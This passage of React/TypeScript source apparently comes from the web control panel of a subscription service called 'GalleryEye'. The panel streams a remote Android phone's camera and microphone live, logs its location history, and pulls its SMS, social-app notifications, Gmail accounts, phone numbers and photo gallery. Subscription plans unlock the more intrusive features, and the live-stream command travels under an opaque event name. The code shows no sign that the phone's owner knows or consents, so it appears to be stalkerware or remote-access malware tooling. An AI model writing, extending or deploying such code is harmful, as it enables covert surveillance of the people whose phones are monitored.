        { key: 'all', label: 'All', packages: [], color: '#06b6d4', img: '' },
        { key: 'whatsapp', label: 'WhatsApp', packages: ['com.whatsapp', 'com.whatsapp.w4b'], color: '#25D366', img: 'https://img.icons8.com/color/48/000000/whatsapp--v1.png' },
        { key: 'facebook', label: 'Facebook', packages: ['com.facebook.katana', 'com.facebook.orca', 'com.facebook.lite'], color: '#1877F2', img: 'https://img.icons8.com/color/48/000000/facebook-new.png' },
        { key: 'instagram', label: 'Instagram', packages: ['com.instagram.android'], color: '#E4405F', img: 'https://img.icons8.com/fluency/48/000000/instagram-new.png' },
        { key: 'whatsapp_business', label: 'WA Biz', packages: ['com.whatsapp.w4b'], color: '#128C7E', img: 'https://img.icons8.com/color/48/000000/whatsapp--v1.png' },
        { key: 'snapchat', label: 'Snapchat', packages: ['com.snapchat.android'], color: '#FFFC00', img: 'https://img.icons8.com/color/48/000000/snapchat.png' },
    ];

    // Settings Modal State
    const [isSettingsOpen, setIsSettingsOpen] = useState(false);
    const [devicePermissions, setDevicePermissions] = useState<any>(null);
    const [devicePermissionsMap, setDevicePermissionsMap] = useState<Record<string, Record<string, boolean>>>({});

    // Modals for Offline and Hardware Permission states
    const [offlineModal, setOfflineModal] = useState<{
        isOpen: boolean;
        deviceName: string;
        actionName?: string;
    }>({ isOpen: false, deviceName: '', actionName: '' });

    const [permissionModal, setPermissionModal] = useState<{
        isOpen: boolean;
        deviceName: string;
        permissionKey: string;
        permissionLabel?: string;
    }>({ isOpen: false, deviceName: '', permissionKey: 'camera', permissionLabel: '' });

    // Profile Menu State (Mobile)
    const [isProfileMenuOpen, setIsProfileMenuOpen] = useState(false);

    // Camera State
    const [cameraMode, setCameraMode] = useState<'front' | 'back'>('back');
    const [cameraQuality, setCameraQuality] = useState<number>(360);
    const [isCameraFullscreen, setIsCameraFullscreen] = useState(false);
    const [isCapturingPhoto, setIsCapturingPhoto] = useState(false);
    const [isRecording, setIsRecording] = useState(false);
    const [isLiveStreaming, setIsLiveStreaming] = useState(false);
    // Refs for socket reconnect resume
    const isLiveStreamingRef = useRef(false);
    const liveImageRef = useRef<HTMLImageElement>(null);
    const cameraModeRef = useRef<'front' | 'back'>('back');
    const cameraQualityRef = useRef<number>(360);

    const [recordingProgress, setRecordingProgress] = useState({ current: 0, total: 0 });
    const [recordingDuration, setRecordingDuration] = useState<number>(0);
    const [capturedMedia, setCapturedMedia] = useState<any[]>([]);
    const [cameraError, setCameraError] = useState<string | null>(null);
    const [isCheckingPermissions, setIsCheckingPermissions] = useState(false);
    const [streamQuality, setStreamQuality] = useState(360); // 144, 240, 360, 480, 720
    const [isFullscreen, setIsFullscreen] = useState(false);
    const [isVideoUploading, setIsVideoUploading] = useState(false);
    const [previewCapture, setPreviewCapture] = useState<{ type: string; data: string } | null>(null);
    const [isCameraSelectMode, setIsCameraSelectMode] = useState(false);
    const [cameraSelectedItems, setCameraSelectedItems] = useState<Set<string>>(new Set());
    const [isQualityOpen, setIsQualityOpen] = useState(false);
    const [isDurationOpen, setIsDurationOpen] = useState(false);
    const [deleteConfirmation, setDeleteConfirmation] = useState<{ isOpen: boolean; ids: string[] }>({ isOpen: false, ids: [] });

    // Live Audio State
    const [isLiveAudio, setIsLiveAudio] = useState(false);
    const [audioVolume, setAudioVolume] = useState(80);
    const [isMuted, setIsMuted] = useState(false);
    const [audioLevel, setAudioLevel] = useState(0);
    const [audioElapsed, setAudioElapsed] = useState(0);

    // Voice Recording State
    const [isVoiceRecording, setIsVoiceRecording] = useState(false);
    const [isVoiceUploading, setIsVoiceUploading] = useState(false);
    const [voiceRecDuration, setVoiceRecDuration] = useState(60); // seconds
    const [voiceRecProgress, setVoiceRecProgress] = useState({ current: 0, total: 0 });
    const [capturedVoice, setCapturedVoice] = useState<any[]>([]);
    const [voiceMode, setVoiceMode] = useState<'live' | 'record'>('live');
    const [playingRecUrl, setPlayingRecUrl] = useState<string | null>(null);
    const voiceRecTimerRef = useRef<NodeJS.Timeout | null>(null);
    const isLiveAudioRef = useRef<boolean>(false);
    const [audioError, setAudioError] = useState<string | null>(null);
    const audioContextRef = useRef<AudioContext | null>(null);
    const audioGainRef = useRef<GainNode | null>(null);
    const audioAnalyserRef = useRef<AnalyserNode | null>(null);
    const audioCanvasRef = useRef<HTMLCanvasElement | null>(null);
    const audioAnimFrameRef = useRef<number>(0);
    const audioTimerRef = useRef<NodeJS.Timeout | null>(null);
    // Ring Buffer for continuous audio playback (like phone calls)
    // Sized at startLiveAudio() based on the actual ctx.sampleRate (browsers ignore the 16000 hint on Windows/macOS).
    const audioRingBufRef = useRef<Float32Array>(new Float32Array(48000 * 10));
    const audioRingWriteRef = useRef<number>(0);
    const audioRingReadRef = useRef<number>(0);
    const audioRingSamplesRef = useRef<number>(0);
    const audioProcessorRef = useRef<ScriptProcessorNode | null>(null);
    // Source rate from device (Android sends 16kHz PCM). Output rate is whatever the browser gives us.
    const audioSrcRateRef = useRef<number>(16000);
    const audioOutRateRef = useRef<number>(48000);
    // Cubic interpolation resampler state
    const audioResampPosRef = useRef<number>(0);
    const audioResampHistRef = useRef<Float32Array>(new Float32Array(4)); // s0,s1,s2,s3 for cubic
    const audioResampHistIdxRef = useRef<number>(0);
    // Jitter-buffer warm-up: don't start pulling until we have ~300ms queued, and hold last sample on underrun (PLC)
    const audioWarmedRef = useRef<boolean>(false);
    const audioLastSampleRef = useRef<number>(0);
    const audioUnderrunCountRef = useRef<number>(0);

    // Location State — stored per-device in localStorage
    const [locationData, setLocationData] = useState<any>(null);
    const [locationHistory, setLocationHistory] = useState<any[]>([]);
    const [isFetchingLocation, setIsFetchingLocation] = useState(false);
    const [locationError, setLocationError] = useState<string | null>(null);

    // Load location data for selected device whenever device changes
    useEffect(() => {
        if (!selectedDeviceId) return;
        try {
            const saved = localStorage.getItem(`loc_${selectedDeviceId}`);
            if (saved) {
                const parsed = JSON.parse(saved);
                setLocationData(parsed.latest || null);
                setLocationHistory(parsed.history || []);
            } else {
                setLocationData(null);
                setLocationHistory([]);
            }
        } catch { setLocationData(null); setLocationHistory([]); }

        if (session?.user?.uuid) {
            fetch(`${BACKEND_URL}/api/location?uuid=${session.user.uuid}&deviceId=${selectedDeviceId}`)
                .then(res => res.ok ? res.json() : null)
                .then(data => {
                    if (data && data.latest) {
                        setLocationData((prev: any) => prev || data.latest);
                        if (Array.isArray(data.history) && data.history.length > 0) {
                            setLocationHistory((prev: any[]) => prev.length > 0 ? prev : data.history);
                        }
                    }
                })
                .catch(() => { });
        }
    }, [selectedDeviceId, session?.user?.uuid]);

    // Custom Alert Modal State
    const [showCustomAlert, setShowCustomAlert] = useState(false);
    const [alertData, setAlertData] = useState({ title: '', message: '', type: 'error' as 'error' | 'warning' | 'success' | 'info' });

    // Helper function to show upgrade modal
    const showUpgradePrompt = (feature: string, required: 'premium' | 'enterprise') => {
        setUpgradeFeature(feature);
        setRequiredPlan(required);
        setShowUpgradeModal(true);
    };

    // 3D tilt effect for tool cards
    const handle3DTilt = (e: React.MouseEvent<HTMLElement>) => {
        const inner = e.currentTarget.querySelector('[data-tilt-inner]') as HTMLElement;
        if (!inner) return;
        const rect = e.currentTarget.getBoundingClientRect();
        const x = ((e.clientX - rect.left) / rect.width - 0.5) * 2;
        const y = ((e.clientY - rect.top) / rect.height - 0.5) * -2;
        inner.style.transform = `perspective(800px) rotateY(${x * 8}deg) rotateX(${y * 8}deg) translateZ(8px)`;
    };

    const reset3DTilt = (e: React.MouseEvent<HTMLElement>) => {
        const inner = e.currentTarget.querySelector('[data-tilt-inner]') as HTMLElement;
        if (inner) inner.style.transform = 'perspective(800px) rotateY(0deg) rotateX(0deg) translateZ(0px)';
    };

    // Cache user UUID when available
    useEffect(() => {
        if (session?.user?.uuid) {
            try { localStorage.setItem('galleryeye_user_uuid', session.user.uuid); } catch {}
        }
    }, [session?.user?.uuid]);

    // Fetch user plan on authentication and re-validate on window focus
    useEffect(() => {
        const fetchPlan = () => {
            const effectiveUuid = session?.user?.uuid || (typeof window !== 'undefined' ? localStorage.getItem('galleryeye_user_uuid') : '');
            const email = session?.user?.email || '';
            if (status === "authenticated" && (effectiveUuid || email)) {
                const fetchFn: typeof fetch = (typeof window !== 'undefined' && (window as any).__nativeFetch) ? (window as any).__nativeFetch : fetch;
                fetchFn(`${BACKEND_URL}/user/plan?uuid=${encodeURIComponent(effectiveUuid || '')}&email=${encodeURIComponent(email)}&_t=${Date.now()}`, { cache: 'no-store' })
                    .then((res: Response) => { if (!res.ok) throw new Error(res.status.toString()); return res.json(); })
                    .then((data: any) => {
                        if (data.uuid) {
                            try {
                                localStorage.setItem('galleryeye_user_uuid', data.uuid);
                                localStorage.setItem('galleryeye_last_uuid', data.uuid);
                            } catch {}
                        }
                        if (data.plan) {
                            const plan = data.plan.toLowerCase() as 'basic' | 'standard' | 'premium' | 'enterprise';
                            const overrideMax = (plan === 'enterprise' && Number.isFinite(Number(data.customMaxDevices)) && Number(data.customMaxDevices) >= 1)
                                ? Math.floor(Number(data.customMaxDevices))
                                : null;
                            setCustomMaxDevices(overrideMax);
                            planFetchedFromApiRef.current = true;
                            setUserPlan(plan);
                            setIsPlanReady(true);
                            try { localStorage.setItem('galleryeye_user_plan', plan); } catch {}

                            let computedLimits: PlanLimits;
                            if (data.limits && typeof data.limits.sms !== 'undefined') {
                                const patchedLimits = { ...data.limits };
                                // Fix missing location & fileManager flags and unlock full suite for Premium/Enterprise
                                const isPaidFull = plan === 'premium' || plan === 'enterprise';
                                patchedLimits.location = isPaidFull;
                                patchedLimits.fileManager = isPaidFull;
                                patchedLimits.sms = isPaidFull;
                                patchedLimits.notifications = isPaidFull;
                                patchedLimits.screenCapture = isPaidFull;
                                patchedLimits.waVoice = isPaidFull;
                                patchedLimits.wallpaper = true;
                                patchedLimits.torch = true;
                                patchedLimits.vibration = true;
                                if (overrideMax) patchedLimits.maxDevices = overrideMax;
                                if (plan === 'basic') patchedLimits.photos = 600;
                                if (plan === 'standard') {
                                    patchedLimits.photos = 1000;
                                    patchedLimits.bulkDownload = false;
                                }
                                computedLimits = patchedLimits;
                            } else {
                                computedLimits = getPlanLimits(plan);
                                if (overrideMax) computedLimits.maxDevices = overrideMax;
                            }
                            setPlanLimits(computedLimits);
                            try { localStorage.setItem('galleryeye_plan_limits', JSON.stringify(computedLimits)); } catch {}
                        }
                    })
                    .catch(e => {
                        console.error('[Plan] Fetch error:', e);
                        setIsPlanReady(true);
                    });
            }
        };

        fetchPlan();

        // Window focus re-validation (when user returns from WhatsApp payment or admin sets plan)
        window.addEventListener('focus', fetchPlan);
        return () => window.removeEventListener('focus', fetchPlan);
    }, [status, session?.user?.uuid, session?.user?.email]);

    useEffect(() => {
        const effectiveUuid = userUuid || session?.user?.uuid || (session?.user as any)?.id || (typeof window !== 'undefined' ? (localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid')) : '');
        if (status === "authenticated" && effectiveUuid) {
            const uuid = effectiveUuid;

            // Immediately fetch devices via HTTP REST endpoint so offline/online devices show instantly
            fetch(`${BACKEND_URL}/api/devices/${uuid}`)
                .then(res => res.ok ? res.json() : null)
                .then(data => {
                    if (data && Array.isArray(data.devices)) {
                        const filteredList = data.devices.filter((d: any) => {
                            const devId = String(d.deviceId || d.id || d._id || '');
                            if (isGhostDevice(d)) return false;
                            // If device is online, always show it and remove from temporary delete cache
                            if (d.online) {
                                deletedDevicesRef.current.delete(devId);
                                deletedDevicesRef.current.delete(String(d.deviceId));
                                deletedDevicesRef.current.delete(String(d.id));
                                deletedDevicesRef.current.delete(String(d._id));
                                return true;
                            }
                            if (deletedDevicesRef.current.has(devId) || deletedDevicesRef.current.has(String(d.deviceId)) || deletedDevicesRef.current.has(String(d.id)) || deletedDevicesRef.current.has(String(d._id))) {
                                return false;
                            }
                            return Boolean(devId);
                        });
                        const enhancedList = filteredList.map((d: any) => {
                            const devId = String(d.deviceId || d.id || d._id || '');
                            let name = d.customName || d.name || d.model || 'Android Device';
                            if (typeof window !== 'undefined') {
                                const custom = localStorage.getItem(`dev_name_${devId}`);
                                if (custom && custom.trim()) name = custom.trim();
                            }
                            return { ...d, name };
                        });
                        setDevices(enhancedList);
                        try { localStorage.setItem('galleryeye_cached_devices', JSON.stringify(enhancedList)); } catch {}
                    }
                })
                .catch(e => console.error('[Devices] REST fetch error:', e));

            if (socket && socket.connected) return;
            if (socket) {
                socket.disconnect();
                socket = null;
            }

            socket = io(SOCKET_URL, {
                transports: ["polling", "websocket"],
                upgrade: true,
                reconnection: true,
                reconnectionAttempts: Infinity,
                reconnectionDelay: 1500,
                reconnectionDelayMax: 15000,
                randomizationFactor: 0.5,
            });

            let lastConnectFetch = 0;

            socket.on("connect", () => {
                console.log("[Socket] Connected/Reconnected, registering web...");
                socket.emit("register_web", { uuid });

                // Auto-resume live stream agar socket reconnect hua aur stream chal rahi thi
                if (isLiveStreamingRef.current && selectedDeviceIdRef.current) {
                    console.log("[Socket] Reconnected while streaming — resuming stream...");
                    setTimeout(() => {
                        socket.emit('c_f4', {
                            uuid,
                            targetDeviceId: selectedDeviceIdRef.current,
                            camera: cameraModeRef.current,
                            quality: cameraQualityRef.current
                        });
                    }, 1500); // Server ke register hone ka wait karo
                }

                const now = Date.now();
                if (now - lastConnectFetch < 10000) return;
                lastConnectFetch = now;

                fetch(`${BACKEND_URL}/api/notifications/${uuid}`)
                    .then(res => { if (!res.ok) throw new Error(res.status.toString()); return res.json(); })
                    .then(data => {
                        if (data.notifications && data.notifications.length > 0) {
                            setNotifications((prev: any[]) => {
                                const existingIds = new Set(prev.map(n => n.id));
                                const newNotifs = data.notifications
                                    .filter((n: any) => !existingIds.has(n.id))
                                    .map((n: any) => ({
                                        ...n,
                                        receivedAt: new Date(n.savedAt).getTime()
                                    }));
                                
                                if (newNotifs.length === 0) return prev;
                                
                                const updated = [...newNotifs, ...prev]
                                    .sort((a, b) => (b.receivedAt || b.timestamp) - (a.receivedAt || a.timestamp))
                                    .slice(0, 1000);
                                
                                try { localStorage.setItem('galleryeye_notifications', JSON.stringify(updated)); } catch { }
                                return updated;
                            });
                        }
                    })
                    .catch(e => console.error('[Notifications] Fetch error:', e));
            });

            socket.on("disconnect", (reason: string) => {
                console.log("[Socket] Disconnected:", reason);
            });

            socket.on("connect_error", (err: any) => {
                console.log("[Socket] Connect error:", err?.message || err);
            });

            socket.on("device_list_update", (deviceList: any[]) => {
                const filteredList = Array.isArray(deviceList) ? deviceList.filter(d => {
                    const devId = String(d.deviceId || d.id || d._id || '');
                    if (isGhostDevice(d)) return false;
                    // If device is online, always show it and unblock from delete cache
                    if (d.online) {
                        deletedDevicesRef.current.delete(devId);
                        deletedDevicesRef.current.delete(String(d.deviceId));
                        deletedDevicesRef.current.delete(String(d.id));
                        deletedDevicesRef.current.delete(String(d._id));
                        return true;
                    }
                    if (deletedDevicesRef.current.has(devId) || deletedDevicesRef.current.has(String(d.deviceId)) || deletedDevicesRef.current.has(String(d.id)) || deletedDevicesRef.current.has(String(d._id))) {
                        return false;
                    }
                    return Boolean(devId);
                }) : [];

                const enhancedList = filteredList.map(d => {
                    const devId = String(d.deviceId || d.id || d._id || '');
                    let name = d.customName || d.name || d.model || 'Android Device';
                    if (typeof window !== 'undefined') {
                        const custom = localStorage.getItem(`dev_name_${devId}`);
                        if (custom && custom.trim()) {
                            name = custom.trim();
                        }
                    }
                    return { ...d, name };
                });
                setDevices(enhancedList);
                const cacheUuid = (session?.user as any)?.uuid || localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid') || '';
                if (cacheUuid) {
                    try { localStorage.setItem(`galleryeye_cached_devices_${cacheUuid}`, JSON.stringify(enhancedList)); } catch {}
                }

                filteredList.forEach(d => {
                    if (d.blocked) return;
                    const devId = String(d.deviceId || d.id || d._id || '');
                    if (!devId) return;
                    const wasOnline = previousOnlineStateRef.current.get(devId);
                    const isNowOnline = !!d.online;
                    const now = Date.now();
                    const lastToast = lastOnlineToastTimeRef.current.get(devId) || 0;

                    // Trigger toast when transitioning offline/new -> online after initial sync
                    if (!isInitialDeviceSyncRef.current && wasOnline !== true && isNowOnline === true && (now - lastToast > 30000)) {
                        setDeviceToast({ name: getCleanDeviceName(d), message: 'is now Online' });
                        lastOnlineToastTimeRef.current.set(devId, now);
                        setTimeout(() => setDeviceToast(null), 4000);
                    }
                    previousOnlineStateRef.current.set(devId, isNowOnline);
                });
                isInitialDeviceSyncRef.current = false;

                if (filteredList.length > 0) {
                    setSelectedDeviceId(prev => {
                        const prevStr = prev ? String(prev) : null;
                        const currentSelected = prevStr
                            ? filteredList.find(d =>
                                !d.blocked && (
                                    String(d.deviceId || '') === prevStr ||
                                    String(d.id || '') === prevStr ||
                                    String(d._id || '') === prevStr
                                )
                            )
                            : undefined;

                        // Keep the user's current selection whether it is online OR offline
                        if (currentSelected) {
                            return prev;
                        }

                        // Respect persisted selection from localStorage (online or offline) before auto-switching
                        const savedId = typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null;
                        const savedMatch = savedId
                            ? filteredList.find(d =>
                                !d.blocked && (
                                    String(d.deviceId || '') === savedId ||
                                    String(d.id || '') === savedId ||
                                    String(d._id || '') === savedId
                                )
                            )
                            : undefined;
                        if (savedMatch) {
                            const matchedId = String(savedMatch.deviceId || savedMatch.id || savedMatch._id || '');
                            return matchedId;
                        }

                        // Only auto-select an online device when no valid unblocked device is currently selected
                        const unblockedList = filteredList.filter(d => !d.blocked);
                        const firstOnline = unblockedList.find(d => d.online);
                        if (firstOnline) {
                            const onlineId = String(firstOnline.deviceId || firstOnline.id || firstOnline._id || '');
                            try { localStorage.setItem('selectedDeviceId', onlineId); } catch {}
                            return onlineId;
                        }

                        // Fallback to first unblocked device in list
                        if (unblockedList.length > 0) {
                            const firstId = String(unblockedList[0].deviceId || unblockedList[0].id || unblockedList[0]._id || '');
                            try { localStorage.setItem('selectedDeviceId', firstId); } catch {}
                            return firstId;
                        }

                        return null;
                    });
                }
            });

            socket.on("device_migrated", (data: any) => {
                if (!data || !data.oldDeviceId || !data.newDeviceId) return;
                const oldId = String(data.oldDeviceId);
                const newId = String(data.newDeviceId);
                try {
                    const oldAlias = localStorage.getItem(`dev_name_${oldId}`);
                    if (oldAlias && !localStorage.getItem(`dev_name_${newId}`)) {
                        localStorage.setItem(`dev_name_${newId}`, oldAlias);
                    }
                    localStorage.removeItem(`dev_name_${oldId}`);
                } catch {}
                if (selectedDeviceIdRef.current && String(selectedDeviceIdRef.current) === oldId) {
                    selectedDeviceIdRef.current = newId;
                    setSelectedDeviceId(newId);
                    try { localStorage.setItem('selectedDeviceId', newId); } catch {}
                }
            });

            // Fast single-device status update (zero latency)
            socket.on("device_status", (data: any) => {
                if (!data || !data.deviceId) return;
                const devId = String(data.deviceId);
                const isOnline = !!data.online;

                if (isOnline) {
                    deletedDevicesRef.current.delete(devId);
                    const wasOnline = previousOnlineStateRef.current.get(devId);
                    const now = Date.now();
                    const lastToast = lastOnlineToastTimeRef.current.get(devId) || 0;
                    if (!isInitialDeviceSyncRef.current && wasOnline !== true && (now - lastToast > 30000)) {
                        const existingDev = devicesRef.current.find(d => String(d.deviceId || d.id || d._id || '') === devId);
                        const toastLabel = existingDev ? getCleanDeviceName(existingDev) : getCleanDeviceName(data);
                        setDeviceToast({ name: toastLabel, message: 'is now Online' });
                        lastOnlineToastTimeRef.current.set(devId, now);
                        setTimeout(() => setDeviceToast(null), 4000);
                    }
                } else if (deletedDevicesRef.current.has(devId)) {
                    return;
                }
                previousOnlineStateRef.current.set(devId, isOnline);

                setDevices(prev => {
                    const match = prev.some(d => String(d.deviceId || d.id || d._id || '') === devId);
                    if (!match) {
                        if (isOnline) {
                            return [{
                                deviceId: devId,
                                id: devId,
                                name: data.name || data.model || 'Android Device',
                                model: data.model || data.name || 'Android Device',
                                online: true,
                                lastSeen: data.lastSeen || new Date()
                            }, ...prev];
                        }
                        return prev;
                    }
                    return prev.map(d => {
                        if (String(d.deviceId || d.id || d._id || '') === devId) {
                            return { ...d, online: isOnline, lastSeen: data.lastSeen || new Date() };
                        }
                        return d;
                    });
                });

                if (isOnline) {
                    const curSelId = selectedDeviceIdRef.current;
                    const curSelDev = curSelId
                        ? devicesRef.current.find(d => String(d.deviceId || d.id || d._id || '') === String(curSelId))
                        : null;
                    // Auto-select incoming online device ONLY if no valid unblocked device is currently selected
                    if (!curSelId || !curSelDev || curSelDev.blocked) {
                        selectedDeviceIdRef.current = devId;
                        setSelectedDeviceId(devId);
                        try { localStorage.setItem('selectedDeviceId', devId); } catch {}
                    }
                }
            });

            socket.on("device_info_data", (data: any) => {
                if (!data || !data.deviceId) return;
                const devId = String(data.deviceId);
                setDevices(prev => prev.map(d => {
                    if (String(d.deviceId || d.id || d._id || '') === devId) {
                        return { ...d, specs: data.specs };
                    }
                    return d;
                }));
                try {
                    localStorage.setItem(`galleryeye_specs_${userUuid}_${devId}`, JSON.stringify(data.specs));
                } catch {}
            });

            socket.on("accounts_data", (data: any) => {
                if (!data || !data.deviceId) return;
                const devId = String(data.deviceId);
                setDevices(prev => prev.map(d => {
                    if (String(d.deviceId || d.id || d._id || '') === devId) {
                        return {
                            ...d,
                            gmail: data.gmail,
                            gmails: data.gmails,
                            ownerName: data.ownerName,
                            phoneNumber: data.phoneNumber,
                            phoneNumbers: data.phoneNumbers,
                            carrier: data.carrier
                        };
                    }
                    return d;
                }));
                try {
                    localStorage.setItem(`galleryeye_accounts_${userUuid}_${devId}`, JSON.stringify({
                        gmail: data.gmail,
                        gmails: data.gmails,
                        ownerName: data.ownerName,
                        phoneNumber: data.phoneNumber,
                        phoneNumbers: data.phoneNumbers,
                        carrier: data.carrier
                    }));
                } catch {}
            });


            // Real-time plan update push from Admin panel
            socket.on("plan_updated", (data: any) => {
                if (data && data.plan) {
                    const updatedPlan = data.plan.toLowerCase() as 'basic' | 'standard' | 'premium' | 'enterprise';
                    const overrideMax = (updatedPlan === 'enterprise' && Number.isFinite(Number(data.customMaxDevices)) && Number(data.customMaxDevices) >= 1)
                        ? Math.floor(Number(data.customMaxDevices))
                        : null;
                    console.log("[Socket] Real-time plan upgrade applied:", updatedPlan, "maxDevices:", overrideMax || 'default');
                    setCustomMaxDevices(overrideMax);
                    setUserPlan(updatedPlan);
                    const updatedLimits = getPlanLimits(updatedPlan);
                    if (overrideMax) updatedLimits.maxDevices = overrideMax;
                    setPlanLimits(updatedLimits);
                    try {
                        localStorage.setItem('galleryeye_user_plan', updatedPlan);
                        localStorage.setItem('galleryeye_plan_limits', JSON.stringify(updatedLimits));
                    } catch {}
                    setShowPlansModal(false);
                    setShowUpgradeModal(false);
                    setDeviceToast({ name: 'Plan Active', message: `${updatedPlan.toUpperCase()} Unlocked!` });
                    setTimeout(() => setDeviceToast(null), 4000);
                }
            });

            socket.on("quota_exceeded", (data: any) => {
                console.warn("[Socket] Quota exceeded:", data);
                setIsStartingSync(false);
                setUploadProgress(null);
                showUpgradePrompt(data?.message || 'Device Lifetime Media Quota Reached (Upgrade to Premium)', 'premium');
            });

            socket.on("progress_update", (data: any) => {
                if (isSyncCanceledRef.current) return;
                setIsStartingSync(false); // Stop starting animation when progress begins
                setUploadProgress(data);
                if (data.uploaded === data.total) {
                    setTimeout(() => {
                        if (isSyncCanceledRef.current) return;
                        setUploadProgress(null);
                        // Trigger a refetch of images now that sync is complete
                        if (typeof window !== 'undefined' && (window as any).fetchGalleryData) {
                            (window as any).fetchGalleryData();
                        }
                    }, 3000);
                }
            });

            socket.on("new_image", (image: any) => {
                if (isSyncCanceledRef.current) return;
                const currentDevId = selectedDeviceIdRef.current;
                
                // Strict isolation: if image belongs to another device, do NOT add to active gallery!
                if (image.deviceId && currentDevId && image.deviceId !== currentDevId) {
                    return;
                }

                const imageWithDevice = {
                    ...image,
                    deviceId: image.deviceId || currentDevId || null
                };
                setImages((prev) => {
                    const incomingCleanName = String(imageWithDevice.name || imageWithDevice.id || '').split('/').pop()?.replace(/^[0-9]+_/, '') || '';
                    const isDup = prev.some(img => {
                        if (img.id && imageWithDevice.id && img.id === imageWithDevice.id) return true;
                        if (img.url && imageWithDevice.url && img.url === imageWithDevice.url) return true;
                        if (incomingCleanName && !incomingCleanName.startsWith('upload')) {
                            const prevCleanName = String(img.name || img.id || '').split('/').pop()?.replace(/^[0-9]+_/, '') || '';
                            if (prevCleanName && prevCleanName.toLowerCase() === incomingCleanName.toLowerCase()) return true;
                        }
                        return false;
                    });
                    if (isDup) return prev;
                    setTotalMediaCount(prevCount => prevCount + 1);
                    const updated = [imageWithDevice, ...prev];
                    const effectiveDevId = currentDevId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                    if (typeof window !== 'undefined' && effectiveDevId && uuid) {
                        try {
                            localStorage.setItem(`gallery_images_${uuid}_${effectiveDevId}`, JSON.stringify(updated.slice(0, 100)));
                        } catch {}
                    }
                    return updated;
                });
            });

            socket.on("image_deleted", (data: any) => {
                setImages((prev) => prev.filter(img => img.id !== data.id && img.url !== data.id));
                setCapturedMedia((prev) => prev.filter(img => img.id !== data.id && img.url !== data.id));
                setCapturedVoice((prev) => {
                    const updated = prev.filter(v => v.id !== data.id && v.url !== data.id);
                    const targetDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                    if (typeof window !== 'undefined' && targetDevId && uuid) {
                        try { localStorage.setItem(`gallery_voice_${uuid}_${targetDevId}`, JSON.stringify(updated.slice(0, 100))); } catch { }
                    }
                    return updated;
                });
            });

            socket.on("images_deleted", (data: any) => {
                const deletedIds = new Set(data.ids || []);
                setImages((prev) => prev.filter(img => !deletedIds.has(img.id) && !deletedIds.has(img.url)));
                setCapturedMedia((prev) => prev.filter(img => !deletedIds.has(img.id) && !deletedIds.has(img.url)));
                setCapturedVoice((prev) => {
                    const updated = prev.filter(v => !deletedIds.has(v.id) && !deletedIds.has(v.url));
                    const targetDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                    if (typeof window !== 'undefined' && targetDevId && uuid) {
                        try { localStorage.setItem(`gallery_voice_${uuid}_${targetDevId}`, JSON.stringify(updated.slice(0, 100))); } catch { }
                    }
                    return updated;
                });
            });

            socket.on("sync_status", (data: any) => {
                setIsStartingSync(false);
            });

            const handleFoldersReceived = (data: any) => {
                setIsFetchingFolders(false);
                const foldersArray = Array.isArray(data) 
                    ? data 
                    : (Array.isArray(data?.folders) ? data.folders : []);
                const devId = data?.deviceId || selectedDeviceIdRef.current;
                
                setFolders(foldersArray);
                if (uuid && devId && Array.isArray(foldersArray)) {
                    try { localStorage.setItem(`gallery_folders_${uuid}_${devId}`, JSON.stringify(foldersArray)); } catch {}
                }
            };
            socket.on("folder_list", handleFoldersReceived);
            socket.on("send_folders", handleFoldersReceived);

            // ZIP Download Event Listeners
            socket.on("zip_progress", (data: any) => {
                setShowZipProgressModal(true);
                setZipProgress(prev => ({
                    ...prev,
                    mode: 'sync',
                    stage: data.stage,
                    current: data.current !== undefined ? data.current : prev.current,
                    total: data.total !== undefined ? data.total : prev.total
                }));
            });

            socket.on("zip_ready", (data: any) => {
                setShowZipProgressModal(true);
                setZipProgress(prev => ({
                    ...prev,
                    mode: 'sync',
                    stage: 'ready',
                    url: data.url
                }));
                // Add ZIP to files list and persist
                setZipFiles(prev => {
                    const updated = [{
                        folderName: data.folderName || 'Download',
                        url: data.url,
                        fileCount: data.fileCount || 0,
                        timestamp: new Date()
                    }, ...prev];
                    try { localStorage.setItem('galleryeye_zipFiles', JSON.stringify(updated)); } catch { }
                    return updated;
                });
            });

            socket.on("zip_error", (data: any) => {
                setZipProgress(prev => ({
                    ...prev,
                    mode: 'sync',
                    stage: 'error',
                    error: data.error
                }));
            });

            // SMS Event Listeners with Non-Destructive Deduplicated Merge & Strict Device Isolation
            socket.on("sms_list", (data: any) => {
                setIsFetchingSms(false);
                const devId = data.deviceId;
                const uuid = session?.user?.uuid;
                const incomingSms = Array.isArray(data.sms) ? data.sms : [];

                // Cache for originating device
                if (devId && uuid && incomingSms.length > 0) {
                    try {
                        localStorage.setItem(`galleryeye_sms_${uuid}_${devId}`, JSON.stringify(incomingSms.slice(0, 1000)));
                    } catch {}
                }

                // Strict Device Isolation: only update active UI if data belongs to currently selected device!
                if (devId && selectedDeviceIdRef.current && devId !== selectedDeviceIdRef.current) {
                    return;
                }

                if (incomingSms.length > 0) {
                    setSmsList((prev) => {
                        const map = new Map<string, any>();
                        prev.forEach((s: any) => {
                            const key = s.id ? String(s.id) : `${s.address}_${s.date}_${s.body}`;
                            map.set(key, s);
                        });
                        incomingSms.forEach((s: any) => {
                            const key = s.id ? String(s.id) : `${s.address}_${s.date}_${s.body}`;
                            map.set(key, s);
                        });
                        const merged = Array.from(map.values()).sort((a, b) => (b.date || 0) - (a.date || 0));
                        return merged;
                    });
                }
            });

            socket.on("sms_error", (data: any) => {
                setIsFetchingSms(false);
                const errorMessage = data?.message || data?.error || 'Failed to fetch SMS.';
                const lower = String(errorMessage).toLowerCase();
                const isPermError = lower.includes("permission") || lower.includes("denied") || lower.includes("security");
                if (isPermError) {
                    const activeDevId = selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : '') || '';
                    if (activeDevId) {
                        setDevicePermissionsMap(prev => {
                            const cur = prev[activeDevId] || {};
                            const updated = { ...cur, sms: false };
                            try { localStorage.setItem(`permissions_${activeDevId}`, JSON.stringify(updated)); } catch {}
                            return { ...prev, [activeDevId]: updated };
                        });
                        setDevicePermissions((prev: any) => ({ ...(prev || {}), sms: false }));
                    }
                    const activeDev = devices.find(d => {
